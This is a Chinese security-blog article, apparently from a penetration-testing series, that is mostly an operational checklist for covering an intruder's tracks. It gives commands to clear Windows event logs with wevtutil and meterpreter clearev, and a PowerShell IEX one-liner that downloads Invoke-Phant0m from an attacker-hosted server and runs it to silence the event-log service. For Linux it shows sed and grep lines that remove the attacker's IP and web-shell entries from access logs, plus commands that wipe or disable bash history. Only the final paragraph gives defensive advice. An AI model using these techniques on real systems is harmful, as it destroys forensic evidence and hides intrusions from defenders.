原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247490895&idx=1&sn=9ea9d2c5a4cf98e541a8ee1c0ca0e128&chksm=c018d747f76f5e51409d243079b02773476c5b556011db9496c6cfca44a0afb9e55e9412675d

# 15 内网渗透最后一环：Windows 与 Linux 痕迹清除清单

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-12-01 08:30

![封面图](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_01.jpg)


内网打到一半，最容易翻车的时刻其实不是打不进去，而是走的时候脚印没擦干净——命令历史、登录记录、Web 访问日志，每一样都能把整条攻击链反推出来。所以痕迹清除是内网渗透的最后一道工序。

这篇把 Windows 和 Linux 两边的方法收成一份清单。Windows 侧讲三件事：日志在哪、怎么用 `wevtutil` 批量清、怎么用 meterpreter 的 `clearev` 和 `event_manager` 快速处理；再进阶一点，用 Invoke-Phant0m 直接把事件日志服务的进程停掉，让新操作压根不落盘。Linux 侧分四类：登录日志、Web 日志、定时任务日志、操作历史。

前提提醒：这些操作全部需要管理员或 root 权限。命令比较密，建议当手册收藏，用的时候直接翻。

## 一、Windows：先搞清日志在哪

**打开方式。** Win+R 输入 `eventvwr.msc`，进入「事件查看器 → Windows 日志」。

**日志文件保存路径：**

```
C:\Windows\System32\winevt\Logs
```

**日志的开关在审核策略里。** 控制面板 → 管理工具 → 本地安全策略 → 本地策略 → 审核策略，可以控制哪些事件被记录（需管理员身份运行）。在事件查看器里对着「安全」右键属性，能看到当前日志的存放路径：

![事件查看器中查看日志路径](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_02.png)

## 二、Windows 日志清理：wevtutil 与 meterpreter

**1. wevtutil.exe。** 它是 Windows 自带的日志管理工具，能检索日志与发布者信息、安装卸载事件清单、运行查询，以及导出、存档、清除日志。

常用查询：

```
:: 获取 security 最近十条日志
wevtutil.exe qe Security /f:text /rd:true /c:10

:: 获取 security 前十条日志
wevtutil.exe qe Security /f:text /c:10

:: 默认 xml 视图（text 视图不会输出 EventRecordID）
wevtutil.exe qe Security /rd:true /c:10
```

导出与清除：

```
:: 导出 security 全部日志到 1.evtx
wevtutil.exe epl security 1.evtx

:: 清除各类日志
wevtutil cl security
wevtutil cl system
wevtutil cl application
wevtutil cl "windows powershell"
```

![wevtutil 执行效果](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_03.png)

其他可用参数：

![wevtutil 参数列表](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_04.png)

**2. meterpreter 清理日志。** 前提同样是管理员权限。要点是四件事一起做：

```
删除渗透过程中上传的所有工具
删除之前添加的账号：net user username /del
清空日志：clearev        （分别清除应用程序、系统、安全三类日志）
关闭所有 meterpreter 连接：sessions -K
```

也可以单独用 event_manager 模块：

```
run event_manager -i      # 查看事件日志
run event_manager -c      # 删除事件日志
```

## 三、进阶：用 Invoke-Phant0m 停掉日志服务

上面是「事后擦」，思路更狠一点的是「让日志压根不生成」——把事件日志服务的进程干掉。工具是 Invoke-Phant0m：

```
https://github.com/hlldz/Invoke-Phant0m
```

配合 Process Hacker 2 做进程分析，能直观看到日志服务线程被停掉：

![Process Hacker 2 进程分析](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_05.png)

原理是只在事件日志服务进程里干掉负责记录的那几个线程，服务本身还在跑，所以不容易被发现。

**具体步骤。** 先把脚本下载到 kali 上：

![Invoke-Phant0m 脚本](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_06.png)

![脚本文件内容](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_07.png)

放进 kali 的 tools 目录：

![放入 kali 的 tools 目录](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_08.png)

kali 上开一个 HTTP 服务，等靶机来下载：

```
python -m http.server
```

![kali 开启 HTTP 服务](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_09.png)

回到 win7，先确认事件日志服务是哪个进程——打开任务管理器，找 Windows 服务主进程 `svchost.exe`，看它的 PID：

![任务管理器查看 svchost 进程](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_10.png)

进服务列表找到 `eventlog`，对应的进程 PID 是 812：

![查看 eventlog 服务对应的 PID](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_11.png)

再用 Process Hacker 打开这个进程看细节：

![Process Hacker 查看该进程](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_12.png)

![展开进程详情](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_13.png)

这张图里日志线程已经是停止状态了——当时实验没截图，事后没能还原成「停止前」的样子：

![日志线程已停止](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_14.png)

正常状态这里是有 log 记录的。既然 kali 上已经起好监听，回 win7 执行脚本：

```
powershell "IEX(new-object system.net.webclient).downloadstring('http://192.168.231.147:8000/Invoke-Phant0m.ps1');Invoke-Phant0m"
```

![在 win7 执行脚本](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_15.png)

![执行回显](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_16.png)

![回显（续）](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_17.png)

kali 侧也能看到请求，说明脚本被下载执行了：

![脚本被成功下载执行](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_18.png)

显示已停止。最后做个验证：创建一个用户，再去事件查看器看有没有对应日志：

![创建用户做验证](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_19.png)

![事件查看器中无新增记录](15_内网渗透最后一环：Windows_与_Linux_痕迹清除清单_img_20.png)

新建用户的操作没有被记录，说明日志记录确实被停掉了。

## 四、Linux：登录日志与 Web 日志

先记住一条：**清除日志同样必须 root 权限**。

**1. 登录日志。** SSH 远程登录会留下登录记录，四个位置各有分工：

| 文件 | 记录内容 |
| --- | --- |
| `/var/log/wtmp` | 成功登录 / 登出的历史记录（`last` 查看） |
| `/var/log/btmp` | 登录失败尝试记录（`lastb` 查看） |
| `/var/log/lastlog` | 最近登录记录（`lastlog` 查看） |
| `/var/log/utmp` | 当前登录的每个用户信息，只保留当前连接的用户（`w`、`who` 查看） |

这些命令的输出包括：登录名、上次登录时间、IP 地址、端口。

**2. Web 日志。** 常见三个位置：

```
/var/log/httpd/access.log      # Apache（RHEL/CentOS）
/var/log/nginx/access.log      # Nginx
/var/log/apache2/access.log    # Apache（Debian/Ubuntu）
```

**3. Web 日志清理：用 grep -v 剔除。** 思路是把要删的那一行过滤掉，剩下的写回原文件：

```
cat /var/log/nginx/access.log | grep -v shell.php > /tmp/a.log
cat /tmp/a.log > /var/log/nginx/access.log
```

先在小文件上验证一下 `grep -v` 的行为：

```
touch a.txt
vi a.txt          # 写入三行：123 456 789

cat a.txt | grep -v 123          # 过滤掉含 123 的行
cat a.txt | grep -v 123 > b.txt  # 结果写入 b.txt
cat b.txt
```

**4. 用 sed 正则删除。** sed 更适合按模式批量删：

```
sed -i -e "/dvwa/d" ./access.log
sed -i -e "/favicon/d" ./access.log     # 删除所有含 favicon 的行
sed -i -e "/192.168.231.147/d" ./access.log   # 删除自己 IP 相关的记录
```

## 五、Linux：定时任务日志与操作历史

**1. 定时任务日志。**

• `/var/log/cron`：记录系统定时任务相关日志，可以用 sed 删除

• `/var/log/secure`：记录验证和授权方面的信息——只要涉及账号和密码的程序都会记在这里，SSH 登录、su 切换、sudo 授权、添加用户、改密码，全都在这个文件里

**2. 操作历史记录。**

```
history            # 显示历史记录
cat ~/.bash_history   # 历史记录文件本体
```

清理的几种姿势：

```
history -w                        # 把当前内存中的历史写入文件
history -c                        # 只清空内存缓存中的历史
> ~/.bash_history                 # 清空历史文件本体
history -w && history -c && > ~/.bash_history   # 三件套：全部清干净

history -d 111                    # 删除指定编号的那一条
cp .bash_history his.txt          # 先备份再操作
sed -i "100,\$d" .bash_history     # 删除第 100 行之后的全部记录
```

**3. 隐藏历史记录。** 更省事的做法是干脆不让它记——开启无痕模式：

```
set +o history     # 关闭命令历史记录
set -o history     # 恢复记录
```

## 写在最后

两端的思路其实不一样：**Windows 是「删 + 停」**——要么把已有日志清掉（wevtutil / clearev），要么把记录日志的线程停掉（Invoke-Phant0m）；**Linux 是「过滤 + 清空」**——`grep -v`、`sed` 按模式剔除，`history` 系列连文件带内存一起清。

站在防御端看，这篇的每一条都在说明同一个道理：**日志一旦只存在本机，就等于存在攻击者手里**。所以真正的对策不是事后去比对日志有没有被动过，而是把日志实时外发——SIEM / 日志服务器集中收集、只读存储、加完整性校验。攻击者能删本机日志，但删不了已经外发出去的那一份。

内网渗透系列到这里告一段落，痕迹清除是最后一块拼图。后面有空会开始写打靶实战，把前面这些环节串成完整的一条链。命令不少，值得存下来慢慢看。
